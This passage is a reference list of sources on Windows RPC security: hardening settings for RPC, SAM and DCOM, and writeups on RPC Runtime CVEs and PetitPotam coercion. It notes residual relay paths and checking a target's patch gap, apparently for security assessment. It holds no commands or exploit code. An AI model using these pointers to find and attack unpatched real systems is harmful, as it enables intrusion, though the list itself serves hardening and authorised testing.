- Microsoft Learn — RPC interface restriction (`RestrictRemoteClients`): https://learn.microsoft.com/en-us/windows-server/security/rpc-interface-restrict

Anonymity / SAMR registry gates:
- Microsoft Learn — Network access: Restrict clients allowed to make remote calls to SAM (`RestrictRemoteSam`; 1607+/2016+ non-DC default `O:SYG:SYD:(A;;RC;;;BA)`): https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/network-access-restrict-clients-allowed-to-make-remote-sam-calls
- Microsoft Learn — Network access: Do not allow anonymous enumeration of SAM accounts (`RestrictAnonymousSAM` defaults): https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/network-access-do-not-allow-anonymous-enumeration-of-sam-accounts-and-shares

DCOM activation hardening:
- Microsoft Support — KB5004442, DCOM Server Security Feature Bypass (CVE-2021-26414): phased rollout, `RequireIntegrityActivationAuthenticationLevel` under HKLM\SOFTWARE\Microsoft\Ole\AppCompat, default-enabled, `PKT_INTEGRITY` for non-anonymous activation, anonymous-activation exemption, events 10036–10038: https://support.microsoft.com/en-us/help/5004442

CVEs:
- Akamai — Critical RCE vulnerabilities in Windows RPC Runtime (CVE-2022-26809; transport reachable over 135/445/various, wormable framing): https://www.akamai.com/blog/security/critical-remote-code-execution-vulnerabilities-windows-rpc-runtime
- MSRC / NVD — CVE-2022-26809 (RPC Runtime RCE, CVSS 9.8): https://nvd.nist.gov/vuln/detail/CVE-2022-26809
- StarLabs patch-Tuesday writeup — CVE-2026-23669 (RPC Runtime use-after-free RCE, March 2026): https://onlyfm252.starlabs.sg/patch-tuesday/2026-03/cve-2026-23669/
- WindowsForum — CVE-2026-83894 (RPC Runtime UAF elevation of privilege, CWE-416): https://windowsforum.com/news/cve-2026-83894-rpc-runtime-elevation-of-privilege-vulnerability.452113/
- Action1 — CVE-2026-118737 (RPC Runtime RCE, improper signature verification CWE-347): https://www.action1.com/vulnerabilities/cve-2026-118737
- Fortra — October 2026 Patch Tuesday (RPC Runtime CVE cluster context): https://www.fortra.com/blog/october-2026-patch-tuesday-analysis
- Rapid7 — PetitPotam / CVE-2021-36942 (EFSRPC coercion; patch blocked only `EfsRpcOpenFileRaw` over LSARPC, other EFSRPC funcs / pipes remain, relay still possible): https://www.rapid7.com/blog/post/2021/08/03/petitpotam-novel-attack-chain-can-fully-compromise-windows-domains-running-ad-cs/
- CERT/CC VU#405600 — PetitPotam partially addressed by CVE-2021-36942 update: https://kb.cert.org/vuls/id/405600

Note: several 2026 RPC-Runtime CVE identifiers above are reported via vendor/aggregator writeups; cross-check each against the MSRC Update Guide for the authoritative affected-build and KB mapping before asserting a target's patch gap.
